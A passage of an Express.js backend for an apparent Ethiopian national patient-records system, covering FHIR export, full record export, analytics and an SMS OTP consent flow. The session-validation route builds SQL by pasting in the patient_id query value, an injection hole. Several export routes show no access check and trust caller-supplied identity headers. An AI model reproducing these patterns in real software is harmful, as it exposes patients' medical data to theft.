  const { patient_id, limit = 50 } = req.query;
  let sql = `
    SELECT a.*, f.name as facility_name
    FROM audit_logs a
    LEFT JOIN facilities f ON a.facility_id = f.id
  `;
  const params = [];

  if (patient_id) {
    sql += ' WHERE a.patient_id = ?';
    params.push(patient_id);
  }

  sql += ` ORDER BY a.created_at DESC LIMIT ?`;
  params.push(parseInt(limit, 10));

  const logs = db.prepare(sql).all(...params);
  res.json(logs);
});

// -------------------------------------------------------------
// 11. HL7 FHIR R4 INTEROPERABILITY ADAPTER
// -------------------------------------------------------------
app.get('/api/fhir/Patient/:id', (req, res) => {
  const patient = db.prepare('SELECT * FROM patients WHERE id = ? OR npdms_id = ?').get(req.params.id, req.params.id);

  if (!patient) {
    return res.status(404).json({ resourceType: 'OperationOutcome', issue: [{ severity: 'error', code: 'not-found', diagnostics: 'Patient not found' }] });
  }

  // Map to HL7 FHIR R4 Patient Resource
  const fhirPatient = {
    resourceType: 'Patient',
    id: patient.id,
    identifier: [
      {
        use: 'official',
        system: 'https://health.gov.et/npdms/patient-id',
        value: patient.npdms_id
      },
      patient.fayda_fin ? {
        use: 'official',
        system: 'https://fayda.et/identity/fin',
        value: patient.fayda_fin
      } : null
    ].filter(Boolean),
    active: true,
    name: [
      {
        use: 'official',
        family: `${patient.father_name} ${patient.grandfather_name || ''}`.trim(),
        given: [patient.first_name]
      },
      patient.first_name_amharic ? {
        use: 'official',
        text: `${patient.first_name_amharic} ${patient.father_name_amharic || ''}`.trim()
      } : null
    ].filter(Boolean),
    telecom: patient.phone_number ? [
      { system: 'phone', value: patient.phone_number, use: 'mobile' }
    ] : [],
    gender: patient.gender.toLowerCase(),
    birthDate: patient.date_of_birth,
    address: [
      {
        use: 'home',
        state: patient.region,
        district: patient.zone_woreda,
        line: [patient.kebele ? `Kebele ${patient.kebele}` : null, patient.house_number ? `H.No ${patient.house_number}` : null].filter(Boolean),
        country: 'ETH'
      }
    ]
  };

  recordAudit(req.headers['x-user-id'] || 'USR-INT-01', 'HIE FHIR Client', 'SYSTEM_ADMIN', 'FAC-JUMC', patient.id, 'EXPORT_FHIR', 'FHIR_PATIENT', 'HL7 FHIR R4 Patient exchange query');

  res.setHeader('Content-Type', 'application/fhir+json');
  res.json(fhirPatient);
});

// FHIR R4 Complete Patient Record Bundle
app.get('/api/fhir/Bundle/:patientId', (req, res) => {
  const patient = db.prepare('SELECT * FROM patients WHERE id = ? OR npdms_id = ?').get(req.params.patientId, req.params.patientId);
  if (!patient) {
    return res.status(404).json({ resourceType: 'OperationOutcome', issue: [{ severity: 'error', code: 'not-found' }] });
  }

  const encounters = db.prepare('SELECT * FROM encounters WHERE patient_id = ?').all(patient.id);
  const diagnoses = db.prepare('SELECT * FROM diagnoses WHERE patient_id = ?').all(patient.id);
  const allergies = db.prepare('SELECT * FROM allergies WHERE patient_id = ?').all(patient.id);
  const prescriptions = db.prepare('SELECT * FROM prescriptions WHERE patient_id = ?').all(patient.id);

  const bundle = {
    resourceType: 'Bundle',
    type: 'collection',
    timestamp: new Date().toISOString(),
    entry: [
      {
        resource: {
          resourceType: 'Patient',
          id: patient.id,
          identifier: [{ system: 'https://health.gov.et/npdms/patient-id', value: patient.npdms_id }],
          name: [{ family: patient.father_name, given: [patient.first_name] }],
          birthDate: patient.date_of_birth,
          gender: patient.gender.toLowerCase()
        }
      },
      ...allergies.map(a => ({
        resource: {
          resourceType: 'AllergyIntolerance',
          id: a.id,
          clinicalStatus: { coding: [{ code: 'active' }] },
          criticality: a.severity === 'LIFE_THREATENING' ? 'high' : 'low',
          code: { text: a.allergen },
          reaction: [{ manifestion: [{ text: a.reaction }] }]
        }
      })),
      ...diagnoses.map(d => ({
        resource: {
          resourceType: 'Condition',
          id: d.id,
          clinicalStatus: { coding: [{ code: 'active' }] },
          code: {
            coding: [{ system: 'http://hl7.org/fhir/sid/icd-10', code: d.icd10_code, display: d.condition_name }],
            text: d.condition_name
          }
        }
      })),
      ...prescriptions.map(p => ({
        resource: {
          resourceType: 'MedicationRequest',
          id: p.id,
          status: p.status === 'ACTIVE' ? 'active' : 'completed',
          medicationCodeableConcept: { text: p.medication_name },
          dosageInstruction: [{ text: `${p.dosage}, ${p.frequency} for ${p.duration}` }]
        }
      }))
    ]
  };

  res.setHeader('Content-Type', 'application/fhir+json');
  res.json(bundle);
});

// -------------------------------------------------------------
// 11b. FULL LONGITUDINAL PATIENT RECORD EXPORT
// -------------------------------------------------------------
app.get('/api/patients/:id/full-record', (req, res) => {
  try {
    const pid = req.params.id;
    const patient = db.prepare(`
      SELECT p.*, f.name AS registered_facility_name
      FROM patients p
      LEFT JOIN facilities f ON p.created_facility_id = f.id
      WHERE p.id = ? OR p.npdms_id = ?
    `).get(pid, pid);
    if (!patient) return res.status(404).json({ error: 'Patient not found' });

    // Allergies
    const allergies = db.prepare(`
      SELECT a.*, f.name AS facility_name, u.full_name AS recorded_by_name
      FROM allergies a
      LEFT JOIN facilities f ON a.facility_id = f.id
      LEFT JOIN users u ON a.recorded_by = u.id
      WHERE a.patient_id = ?
      ORDER BY a.recorded_at DESC
    `).all(patient.id);

    // Encounters with vitals/SOAP parsed
    const encounters = db.prepare(`
      SELECT e.*, u.full_name AS provider_name, f.name AS facility_name
      FROM encounters e
      LEFT JOIN users u ON e.provider_id = u.id
      LEFT JOIN facilities f ON e.facility_id = f.id
      WHERE e.patient_id = ?
      ORDER BY e.started_at DESC
    `).all(patient.id).map(enc => {
      let vitals = null, soap_notes = null;
      try { vitals = enc.vitals_json ? JSON.parse(enc.vitals_json) : null; } catch (e) {}
      try { soap_notes = enc.soap_notes_json ? JSON.parse(enc.soap_notes_json) : null; } catch (e) {}
      return { ...enc, vitals, soap_notes };
    });

    // Diagnoses
    const diagnoses = db.prepare(`
      SELECT d.*, u.full_name AS provider_name, f.name AS facility_name
      FROM diagnoses d
      LEFT JOIN encounters e ON d.encounter_id = e.id
      LEFT JOIN users u ON e.provider_id = u.id
      LEFT JOIN facilities f ON e.facility_id = f.id
      WHERE d.patient_id = ?
      ORDER BY d.recorded_at DESC
    `).all(patient.id);

    // Prescriptions
    const prescriptions = db.prepare(`
      SELECT p.*, u.full_name AS prescriber_name, f.name AS facility_name
      FROM prescriptions p
      LEFT JOIN users u ON p.prescribed_by = u.id
      LEFT JOIN facilities f ON p.facility_id = f.id
      WHERE p.patient_id = ?
      ORDER BY p.prescribed_at DESC
    `).all(patient.id);

    // Lab investigations
    const labs = db.prepare(`
      SELECT l.*, u.full_name AS ordered_by_name, f.name AS facility_name
      FROM lab_investigations l
      LEFT JOIN users u ON l.ordered_by = u.id
      LEFT JOIN facilities f ON l.ordered_facility_id = f.id
      WHERE l.patient_id = ?
      ORDER BY l.ordered_at DESC
    `).all(patient.id);

    // Procedures
    const procedures = db.prepare(`
      SELECT p.*, u.full_name AS surgeon_name, f.name AS facility_name
      FROM procedures p
      LEFT JOIN users u ON p.surgeon_id = u.id
      LEFT JOIN facilities f ON p.facility_id = f.id
      WHERE p.patient_id = ?
      ORDER BY p.performed_at DESC
    `).all(patient.id);

    // Admissions
    const admissions = db.prepare(`
      SELECT a.*, f.name AS facility_name, u.full_name AS admitting_doctor_name
      FROM admissions a
      LEFT JOIN facilities f ON a.facility_id = f.id
      LEFT JOIN users u ON a.admitting_doctor_id = u.id
      WHERE a.patient_id = ?
      ORDER BY a.admitted_at DESC
    `).all(patient.id);

    // Appointments
    const appointments = db.prepare(`
      SELECT a.*, u.full_name AS doctor_name, f.name AS facility_name
      FROM appointments a
      LEFT JOIN users u ON a.doctor_id = u.id
      LEFT JOIN facilities f ON a.facility_id = f.id
      WHERE a.patient_id = ?
      ORDER BY a.appointment_date DESC
    `).all(patient.id);

    // Referrals
    const referrals = db.prepare(`
      SELECT r.*, u.full_name AS referring_clinician_name,
             f1.name AS from_facility_name, f2.name AS to_facility_name
      FROM referrals r
      LEFT JOIN users u ON r.referring_clinician_id = u.id
      LEFT JOIN facilities f1 ON r.from_facility_id = f1.id
      LEFT JOIN facilities f2 ON r.to_facility_id = f2.id
      WHERE r.patient_id = ?
      ORDER BY r.created_at DESC
    `).all(patient.id);

    // Vaccinations
    const vaccinations = db.prepare(`
      SELECT v.*, f.name AS facility_name
      FROM vaccinations v
      LEFT JOIN facilities f ON v.facility_id = f.id
      WHERE v.patient_id = ?
      ORDER BY v.date_given DESC
    `).all(patient.id);

    // Maternal records
    let maternalRecords = [];
    try {
      maternalRecords = db.prepare(`
        SELECT m.*, u.full_name AS provider_name, f.name AS facility_name
        FROM maternal_records m
        LEFT JOIN users u ON m.provider_id = u.id
        LEFT JOIN facilities f ON m.facility_id = f.id
        WHERE m.patient_id = ?
        ORDER BY m.recorded_at DESC
      `).all(patient.id);
    } catch (e) {}

    const legalName = [patient.first_name, patient.father_name, patient.grandfather_name]
      .filter(Boolean).join(' ');
    const safeFileName = `${legalName.replace(/[^a-zA-Z0-9_\-]/g, '_')}_${patient.npdms_id}.json`;

    const record = {
      metadata: {
        export_version: '2.0',
        system: 'Ethiopian National Patient Data Management System (NPDMS)',
        ministry: 'Federal Ministry of Health - Ethiopia',
        generated_at: new Date().toISOString(),
        npdms_id: patient.npdms_id,
        fayda_fin: patient.fayda_fin || 'UNLINKED',
        patient_name: legalName,
        patient_amharic_name: [patient.first_name_amharic, patient.father_name_amharic].filter(Boolean).join(' ') || null,
        record_summary: {
          allergies: allergies.length,
          encounters: encounters.length,
          diagnoses: diagnoses.length,
          prescriptions: prescriptions.length,
          lab_investigations: labs.length,
          procedures: procedures.length,
          admissions: admissions.length,
          appointments: appointments.length,
          referrals: referrals.length,
          vaccinations: vaccinations.length,
          maternal_records: maternalRecords.length
        }
      },
      demographics: patient,
      allergies,
      encounters,
      diagnoses,
      prescriptions,
      lab_investigations: labs,
      procedures,
      admissions,
      appointments,
      referrals,
      vaccinations,
      maternal_records: maternalRecords
    };

    recordAudit(
      req.headers['x-user-id'] || 'USR-INT-01',
      req.headers['x-user-name'] || 'Clinician / Export User',
      req.headers['x-user-role'] || 'SYSTEM',
      req.headers['x-facility-id'] || 'FAC-JUMC',
      patient.id,
      'FULL_RECORD_EXPORT',
      'LONGITUDINAL_RECORD',
      `Full longitudinal record exported for ${patient.npdms_id}`,
      req.ip || '127.0.0.1'
    );

    const { format } = req.query;
    if (format === 'download') {
      res.setHeader('Content-Disposition', `attachment; filename="${safeFileName}"`);
    }
    res.setHeader('Content-Type', 'application/json');
    res.json(record);
  } catch (err) {
    console.error('Full record export error:', err);
    res.status(500).json({ error: 'Failed to export patient record', details: err.message });
  }
});

// -------------------------------------------------------------
// 12. OPERATIONAL ANALYTICS & HOSPITAL DASHBOARD
// -------------------------------------------------------------
app.get('/api/analytics/dashboard', (req, res) => {
  const patientTotal = db.prepare('SELECT COUNT(*) as count FROM patients').get().count;
  const faydaVerified = db.prepare("SELECT COUNT(*) as count FROM patients WHERE fayda_status = 'VERIFIED'").get().count;
  const encounterTotal = db.prepare('SELECT COUNT(*) as count FROM encounters').get().count;
  const referralTotal = db.prepare('SELECT COUNT(*) as count FROM referrals').get().count;
  const pendingLabs = db.prepare("SELECT COUNT(*) as count FROM lab_investigations WHERE status = 'ORDERED'").get().count;
  const activeRx = db.prepare("SELECT COUNT(*) as count FROM prescriptions WHERE status = 'ACTIVE'").get().count;
  const pendingDuplicates = db.prepare("SELECT COUNT(*) as count FROM duplicate_reviews WHERE status = 'PENDING_REVIEW'").get().count;
  const emergencyBreakGlassCount = db.prepare("SELECT COUNT(*) as count FROM audit_logs WHERE action = 'BREAK_GLASS'").get().count;

  // Breakdown by facility
  const facilityBreakdown = db.prepare(`
    SELECT f.name, f.code, COUNT(e.id) as encounter_count
    FROM facilities f
    LEFT JOIN encounters e ON f.id = e.facility_id
    GROUP BY f.id
  `).all();

  res.json({
    metrics: {
      patientTotal,
      faydaVerified,
      faydaVerificationRate: patientTotal > 0 ? Math.round((faydaVerified / patientTotal) * 100) : 0,
      encounterTotal,
      referralTotal,
      pendingLabs,
      activeRx,
      pendingDuplicates,
      emergencyBreakGlassCount
    },
    facilityBreakdown
  });
});

// =============================================================
// 13. OTP AUTHORIZATION GATEWAY — Cross-Hospital Record Sharing
// =============================================================

// OTP utility: generate a random 6-digit code
function generateOTP() {
  return Math.floor(100000 + Math.random() * 900000).toString();
}

// Mask phone number for display: +251-91-765-4321 → +251-91-***-4321
function maskPhone(phone) {
  if (!phone) return '***';
  const parts = phone.split('-');
  if (parts.length >= 4) {
    return parts.slice(0, 2).join('-') + '-***-' + parts[parts.length - 1];
  }
  return phone.slice(0, 7) + '***' + phone.slice(-3);
}

// STEP 1: Request OTP — called when a NEW hospital wants to access an existing patient's records
// Triggers OTP generation, records the request, and simulates SMS delivery to patient
app.post('/api/otp/request', (req, res) => {
  const {
    patient_id, fayda_fin,
    requesting_facility_id, requesting_user_id, requesting_user_name,
    access_scope
  } = req.body;

  // Resolve patient by NPDMS ID, Fayda FIN, or internal ID
  let patient = null;
  if (patient_id) {
    patient = db.prepare('SELECT * FROM patients WHERE id = ? OR npdms_id = ?').get(patient_id, patient_id);
  } else if (fayda_fin) {
    patient = db.prepare('SELECT * FROM patients WHERE fayda_fin = ?').get(fayda_fin);
  }

  if (!patient) {
    return res.status(404).json({
      error: 'Patient not found in NPDMS. Please verify the Fayda FIN or NPDMS ID and ensure the patient is registered.'
    });
  }

  if (!patient.phone_number) {
    return res.status(422).json({
      error: 'Patient has no verified mobile number on record. OTP cannot be delivered. Use the Break-Glass emergency protocol or manual registration.',
      fallback: 'BREAK_GLASS_OR_MANUAL'
    });
  }

  // Check whether a pending OTP already exists for this patient from same requesting facility
  const existingPending = db.prepare(`
    SELECT * FROM otp_requests
    WHERE patient_id = ? AND requesting_facility_id = ? AND status = 'PENDING' AND expires_at > datetime('now')
  `).get(patient.id, requesting_facility_id);

  if (existingPending) {
    // Return existing pending OTP context (don't re-generate within 2 minutes)
    const timeSinceCreation = new Date() - new Date(existingPending.created_at);
    if (timeSinceCreation < 2 * 60 * 1000) {
      return res.json({
        status: 'PENDING',
        otp_request_id: existingPending.id,
        message: 'An OTP was already sent to this patient. Please wait for them to provide the code.',
        phone_sent_to: existingPending.phone_number_sent_to,
        expires_at: existingPending.expires_at,
        ...(IS_SIM_MODE ? { demo_otp: existingPending.otp_code, sms_mode: 'SIMULATED' } : { sms_mode: 'LIVE' }),
      });
    }
  }

  // Generate new OTP
  const otpCode = generateOTP();
  const otpId = 'OTP-' + crypto.randomUUID().slice(0, 8).toUpperCase();

  // Expiry: 5 minutes from now per security requirements (stored in UTC)
  const expiresAt = new Date(Date.now() + 5 * 60 * 1000).toISOString().slice(0, 19).replace('T', ' ');

  const maskedPhone = maskPhone(patient.phone_number);

  db.prepare(`
    INSERT INTO otp_requests (
      id, patient_id, requesting_facility_id, requesting_user_id, requesting_user_name,
      otp_code, otp_purpose, phone_number_sent_to, status, expires_at, patient_notified, created_at
    ) VALUES (?, ?, ?, ?, ?, ?, 'CROSS_HOSPITAL_RECORD_ACCESS', ?, 'PENDING', ?, 1, datetime('now'))
  `).run(
    otpId,
    patient.id,
    requesting_facility_id,
    requesting_user_id || 'USR-REG-01',
    requesting_user_name || 'Registration Officer',
    otpCode,
    maskedPhone,
    expiresAt
  );

  // Audit this request
  recordAudit(
    requesting_user_id,
    requesting_user_name,
    'REGISTRATION_OFFICER',
    requesting_facility_id,
    patient.id,
    'OTP_REQUEST',
    'CROSS_HOSPITAL_ACCESS',
    `OTP generated for cross-hospital record sharing. Requesting facility: ${requesting_facility_id}. OTP sent to ${maskedPhone}.`
  );

  // === SMS DELIVERY (real via AfricasTalking, or simulation fallback) ===
  const otpMessage = `NPDMS-MOH: Dear ${patient.first_name}, your one-time code for sharing your medical records with ${requesting_user_name || 'a clinician'} is: ${otpCode}. Valid 5 mins. Do NOT share. Queries: 8282.`;
  sendOtp(patient.phone_number, otpCode, patient.first_name).catch(err =>
    console.error('[PATIENT-OTP SMS] Gateway error:', err.message)
  );
  console.log(`[OTP] ${IS_SIM_MODE ? 'SIMULATED' : 'LIVE'} SMS => ${patient.phone_number} | OTP: ${IS_SIM_MODE ? otpCode : '(hidden)'}`);

  res.status(201).json({
    status: 'PENDING',
    otp_request_id: otpId,
    patient_name: `${patient.first_name} ${patient.father_name}`,
    npdms_id: patient.npdms_id,
    fayda_status: patient.fayda_status,
    phone_sent_to: maskedPhone,
    expires_at: expiresAt,
    sms_mode: IS_SIM_MODE ? 'SIMULATED' : 'LIVE',
    message: `A 6-digit OTP has been sent to the patient's verified Fayda-linked mobile number (${maskedPhone}). Ask the patient to provide the code they received.`,
    ...(IS_SIM_MODE ? {
      demo_otp: otpCode,
      demo_note: 'Simulation mode: OTP shown here. In production (live SMS), it is never returned in the API response.'
    } : {})
  });
});

// STEP 2: Verify OTP — patient hands the code to the registration officer
// If valid: grants a time-limited access session token and creates consent record
app.post('/api/otp/verify', (req, res) => {
  const { otp_request_id, otp_code, requesting_user_id, requesting_user_name, requesting_facility_id } = req.body;

  if (!otp_request_id || !otp_code) {
    return res.status(400).json({ error: 'OTP request ID and OTP code are both required.' });
  }

  const otpRecord = db.prepare('SELECT * FROM otp_requests WHERE id = ?').get(otp_request_id);

  if (!otpRecord) {
    return res.status(404).json({ error: 'OTP request not found.' });
  }

  // Check status
  if (otpRecord.status === 'VERIFIED' || otpRecord.status === 'USED') {
    return res.status(409).json({
      error: 'This OTP has already been used. Please request a new authorization code.',
      status: otpRecord.status
    });
  }

  if (otpRecord.status === 'LOCKED') {
    return res.status(429).json({
      error: 'This OTP authorization request has been LOCKED due to too many failed attempts (3/3). Please initiate a fresh OTP request.',
      status: 'LOCKED'
    });
  }

  if (otpRecord.status === 'EXPIRED') {
    return res.status(410).json({
      error: 'This OTP has expired. Please request a new code (OTPs are valid for 5 minutes only).',
      status: 'EXPIRED'
    });
  }

  if (otpRecord.status === 'CANCELLED') {
    return res.status(410).json({ error: 'This OTP request was cancelled.', status: 'CANCELLED' });
  }

  // Check expiry (belt-and-suspenders check against current time)
  const now = new Date();
  // Parse stored UTC timestamp (stored without 'Z' suffix — append it for correct comparison)
  const expiresAt = new Date(otpRecord.expires_at.replace(' ', 'T') + 'Z');
  if (now > expiresAt) {
    db.prepare("UPDATE otp_requests SET status = 'EXPIRED' WHERE id = ?").run(otp_request_id);
    return res.status(410).json({
      error: `OTP has expired at ${otpRecord.expires_at}. Please request a fresh authorization code.`,
      status: 'EXPIRED'
    });
  }

  // Validate the OTP code
  if (otp_code.trim() !== otpRecord.otp_code) {
    const attempts = (otpRecord.failed_attempts || 0) + 1;
    if (attempts >= 3) {
      db.prepare("UPDATE otp_requests SET failed_attempts = ?, status = 'LOCKED' WHERE id = ?").run(attempts, otp_request_id);
      recordAudit(
        requesting_user_id,
        requesting_user_name,
        'REGISTRATION_OFFICER',
        requesting_facility_id,
        otpRecord.patient_id,
        'OTP_LOCKED',
        'CROSS_HOSPITAL_ACCESS',
        `OTP authorization locked after 3 consecutive failed attempts on request ${otp_request_id}. Access suspended.`
      );
      return res.status(429).json({
        error: 'Too many incorrect attempts (3/3). This OTP authorization request has been LOCKED for patient security. Please generate a new code.',
        status: 'LOCKED',
        attempts
      });
    } else {
      db.prepare("UPDATE otp_requests SET failed_attempts = ? WHERE id = ?").run(attempts, otp_request_id);
      recordAudit(
        requesting_user_id,
        requesting_user_name,
        'REGISTRATION_OFFICER',
        requesting_facility_id,
        otpRecord.patient_id,
        'OTP_FAILED',
        'CROSS_HOSPITAL_ACCESS',
        `Incorrect OTP entered for request ${otp_request_id} (Attempt ${attempts}/3).`
      );
      return res.status(401).json({
        error: `Incorrect OTP code. Attempt ${attempts} of 3. Please check the SMS and try again.`,
        status: 'INVALID',
        attempts_remaining: 3 - attempts
      });
    }
  }

  // OTP is VALID → generate a 60-minute session access token
  const sessionToken = crypto.randomUUID().replace(/-/g, '').toUpperCase();
  const sessionExpiresAt = new Date(Date.now() + 60 * 60 * 1000).toISOString().slice(0, 19).replace('T', ' ');

  // Mark OTP as verified and store the session token
  db.prepare(`
    UPDATE otp_requests
    SET status = 'VERIFIED', verified_at = datetime('now'),
        access_session_token = ?, session_expires_at = ?
    WHERE id = ?
  `).run(sessionToken, sessionExpiresAt, otp_request_id);

  // Create consent record
  const consentId = 'CONSENT-' + crypto.randomUUID().slice(0, 8).toUpperCase();
  const accessScope = JSON.stringify([
    'DEMOGRAPHICS', 'ALLERGIES', 'DIAGNOSES', 'PRESCRIPTIONS',
    'LAB_RESULTS', 'PROCEDURES', 'ENCOUNTER_NOTES', 'REFERRALS', 'DISCHARGE_SUMMARIES'
  ]);

  db.prepare(`
    INSERT INTO record_access_consents (
      id, otp_request_id, patient_id, authorized_facility_id, authorized_user_id,
      access_scope, granted_at, expires_at, is_active
    ) VALUES (?, ?, ?, ?, ?, ?, datetime('now'), ?, 1)
  `).run(
    consentId,
    otp_request_id,
    otpRecord.patient_id,
    requesting_facility_id,
    requesting_user_id || otpRecord.requesting_user_id,
    accessScope,
    sessionExpiresAt
  );

  // Audit the successful authorization
  recordAudit(
    requesting_user_id || otpRecord.requesting_user_id,
    requesting_user_name || otpRecord.requesting_user_name,
    'REGISTRATION_OFFICER',
    requesting_facility_id,
    otpRecord.patient_id,
    'OTP_VERIFIED',
    'CROSS_HOSPITAL_ACCESS',
    `Patient authorized cross-hospital record sharing. Session token issued. Session valid until ${sessionExpiresAt}. Consent ID: ${consentId}.`
  );

  // Retrieve full patient record now that consent is granted
  const patient = db.prepare(`
    SELECT p.*, f.name as registered_facility_name
    FROM patients p LEFT JOIN facilities f ON p.created_facility_id = f.id
    WHERE p.id = ?
  `).get(otpRecord.patient_id);

  const allergies = db.prepare("SELECT * FROM allergies WHERE patient_id = ? AND status = 'ACTIVE'").all(otpRecord.patient_id);
  const activeMeds = db.prepare("SELECT * FROM prescriptions WHERE patient_id = ? AND status = 'ACTIVE'").all(otpRecord.patient_id);
  const encounters = db.prepare(`
    SELECT e.*, f.name as facility_name, f.code as facility_code, u.full_name as provider_name
    FROM encounters e
    JOIN facilities f ON e.facility_id = f.id
    JOIN users u ON e.provider_id = u.id
    WHERE e.patient_id = ?
    ORDER BY e.started_at DESC
  `).all(otpRecord.patient_id);

  const diagnoses = db.prepare('SELECT * FROM diagnoses WHERE patient_id = ? ORDER BY recorded_at DESC').all(otpRecord.patient_id);
  const labs = db.prepare("SELECT * FROM lab_investigations WHERE patient_id = ? AND status = 'COMPLETED' ORDER BY completed_at DESC").all(otpRecord.patient_id);
  const procedures = db.prepare('SELECT * FROM procedures WHERE patient_id = ? ORDER BY performed_at DESC').all(otpRecord.patient_id);
  const referrals = db.prepare('SELECT * FROM referrals WHERE patient_id = ? ORDER BY created_at DESC').all(otpRecord.patient_id);

  // Parse JSON fields
  const enrichedEncounters = encounters.map(enc => {
    let vitals = null;
    let soapNotes = null;
    try { vitals = enc.vitals_json ? JSON.parse(enc.vitals_json) : null; } catch (e) {}
    try { soapNotes = enc.soap_notes_json ? JSON.parse(enc.soap_notes_json) : null; } catch (e) {}
    return { ...enc, vitals, soapNotes };
  });

  res.json({
    authorization: {
      status: 'AUTHORIZED',
      consent_id: consentId,
      session_token: sessionToken,
      session_expires_at: sessionExpiresAt,
      access_scope: JSON.parse(accessScope),
      message: 'Patient has successfully authorized access to their medical records. Access session is valid for 60 minutes.'
    },
    patient: {
      ...patient,
      allergies,
      activeMedications: activeMeds
    },
    medicalRecord: {
      encounters: enrichedEncounters,
      diagnoses,
      labs,
      procedures,
      referrals
    }
  });
});

// STEP 3: Check OTP Request Status (for polling)
app.get('/api/otp/status/:otpRequestId', (req, res) => {
  const record = db.prepare('SELECT id, status, expires_at, verified_at, phone_number_sent_to, patient_id FROM otp_requests WHERE id = ?').get(req.params.otpRequestId);
  if (!record) return res.status(404).json({ error: 'OTP request not found' });
  res.json(record);
});

// STEP 4: Cancel an OTP Request (patient denies consent)
app.post('/api/otp/cancel/:otpRequestId', (req, res) => {
  const { user_id, user_name, facility_id } = req.body;
  const record = db.prepare('SELECT * FROM otp_requests WHERE id = ?').get(req.params.otpRequestId);

  if (!record) return res.status(404).json({ error: 'OTP request not found' });

  db.prepare("UPDATE otp_requests SET status = 'CANCELLED' WHERE id = ?").run(req.params.otpRequestId);

  recordAudit(
    user_id,
    user_name,
    'REGISTRATION_OFFICER',
    facility_id,
    record.patient_id,
    'OTP_CANCELLED',
    'CROSS_HOSPITAL_ACCESS',
    'Patient denied consent or officer cancelled the cross-hospital record sharing request.'
  );

  res.json({ success: true, message: 'OTP request cancelled. Patient consent not granted.' });
});

// STEP 5: List all OTP requests (for Audit / Administrative oversight)
app.get('/api/otp/history', (req, res) => {
  const { patient_id, limit = 50 } = req.query;
  let sql = `
    SELECT o.*,
      p.first_name, p.father_name, p.npdms_id,
      f.name as requesting_facility_name, f.code as requesting_facility_code
    FROM otp_requests o
    JOIN patients p ON o.patient_id = p.id
    JOIN facilities f ON o.requesting_facility_id = f.id
  `;
  const params = [];

  if (patient_id) {
    sql += ' WHERE o.patient_id = ?';
    params.push(patient_id);
  }

  sql += ' ORDER BY o.created_at DESC LIMIT ?';
  params.push(parseInt(limit));

  const records = db.prepare(sql).all(...params);
  res.json(records);
});

// STEP 6: Validate a session token (middleware-style check for protected record access)
app.get('/api/otp/validate-session', (req, res) => {
  const { token, patient_id } = req.query;
  if (!token) return res.status(400).json({ valid: false, error: 'Session token required' });

  const session = db.prepare(`
    SELECT o.*, p.first_name, p.father_name, p.npdms_id
    FROM otp_requests o
    JOIN patients p ON o.patient_id = p.id
    WHERE o.access_session_token = ?
      AND o.status = 'VERIFIED'
      AND o.session_expires_at > datetime('now')
      ${patient_id ? "AND o.patient_id = '" + patient_id + "'" : ''}
  `).get(token);

  if (!session) {
    return res.json({ valid: false, reason: 'Session expired or not found. Please re-authorize.' });
  }

  res.json({
    valid: true,
    patient_id: session.patient_id,
    patient_name: `${session.first_name} ${session.father_name}`,
    npdms_id: session.npdms_id,
    session_expires_at: session.session_expires_at,
    requesting_facility: session.requesting_facility_id
  });
});

// =============================================================
// API HEALTH & DOCUMENTATION ROOT
// =============================================================
app.get('/api/routes', (req, res) => {
  res.json({
    service: 'Ethiopian NPDMS Backend API',
    version: '1.0.0-MVP',
    modules: {
      health: 'GET /api/health',
      facilities: 'GET /api/facilities',
      patients: 'GET /api/patients | POST /api/patients | GET /api/patients/:id',
      fayda: 'POST /api/fayda/lookup | POST /api/fayda/link/:patientId',
      otp: {
        step1_request: 'POST /api/otp/request',
        step2_verify: 'POST /api/otp/verify',
        step3_status: 'GET /api/otp/status/:id',
        step4_cancel: 'POST /api/otp/cancel/:id',
        history: 'GET /api/otp/history',
        validate_session: 'GET /api/otp/validate-session'
      },
      encounters: 'GET /api/encounters/patient/:id | POST /api/encounters',
      allergies: 'POST /api/allergies',
      prescriptions: 'GET /api/prescriptions/patient/:id | POST /api/prescriptions/safety-check | POST /api/prescriptions/:id/dispense',
      pharmacy: 'GET /api/pharmacy/queue',
      labs: 'GET /api/labs/queue | POST /api/labs/:id/publish',
      referrals: 'GET /api/referrals | POST /api/referrals | POST /api/referrals/:id/respond',
      emergency: 'POST /api/emergency/break-glass',
      duplicates: 'GET /api/duplicates | POST /api/duplicates/resolve',
      audit: 'GET /api/audit-logs',
      fhir: 'GET /api/fhir/Patient/:id | GET /api/fhir/Bundle/:id',
      analytics: 'GET /api/analytics/dashboard'
    }
  });
});

// =============================================================
// 14. ADMIN GOVERNANCE PANEL — Full System Control Endpoints
// =============================================================

// GET /api/admin/overview — System-wide KPIs for the master control panel
app.get('/api/admin/overview', (req, res) => {
  try {
    const totalPatients    = db.prepare('SELECT COUNT(*) as c FROM patients').get().c;
    const faydaVerified    = db.prepare("SELECT COUNT(*) as c FROM patients WHERE fayda_status = 'VERIFIED'").get().c;
    const totalEncounters  = db.prepare('SELECT COUNT(*) as c FROM encounters').get().c;
    const activeAdmissions = db.prepare("SELECT COUNT(*) as c FROM admissions WHERE status = 'ADMITTED'").get().c;
    const pendingReferrals = db.prepare("SELECT COUNT(*) as c FROM referrals WHERE status = 'PENDING'").get().c;
    const activeRx         = db.prepare("SELECT COUNT(*) as c FROM prescriptions WHERE status = 'ACTIVE'").get().c;
    const pendingLabs      = db.prepare("SELECT COUNT(*) as c FROM lab_investigations WHERE status = 'ORDERED'").get().c;
    const pendingDups      = db.prepare("SELECT COUNT(*) as c FROM duplicate_reviews WHERE status = 'PENDING_REVIEW'").get().c;
    const breakGlassCount  = db.prepare("SELECT COUNT(*) as c FROM audit_logs WHERE action = 'BREAK_GLASS'").get().c;
    const totalStaff       = db.prepare("SELECT COUNT(*) as c FROM users WHERE is_active = 1").get().c;
    const totalFacilities  = db.prepare("SELECT COUNT(*) as c FROM facilities WHERE is_active = 1").get().c;
    const auditEventsToday = db.prepare("SELECT COUNT(*) as c FROM audit_logs WHERE date(created_at) = date('now')").get().c;

    // Recent audit logs (last 10)
    const recentAudit = db.prepare(`
      SELECT id, user_name, user_role, action, resource_type, facility_id, patient_id, created_at
      FROM audit_logs ORDER BY created_at DESC LIMIT 10
    `).all();

    // Facility breakdown with full stats
    const facilities = db.prepare(`
      SELECT f.id, f.name, f.code, f.type, f.region, f.bed_capacity, f.is_active, f.fayda_connected,
        (SELECT COUNT(*) FROM patients p WHERE p.created_facility_id = f.id) as patient_count,
        (SELECT COUNT(*) FROM encounters e WHERE e.facility_id = f.id) as encounter_count,
        (SELECT COUNT(*) FROM users u WHERE u.facility_id = f.id AND u.is_active = 1) as staff_count,
        (SELECT COUNT(*) FROM admissions a WHERE a.facility_id = f.id AND a.status = 'ADMITTED') as active_admissions,
        (SELECT COUNT(*) FROM referrals r WHERE r.from_facility_id = f.id) as outgoing_referrals
      FROM facilities f
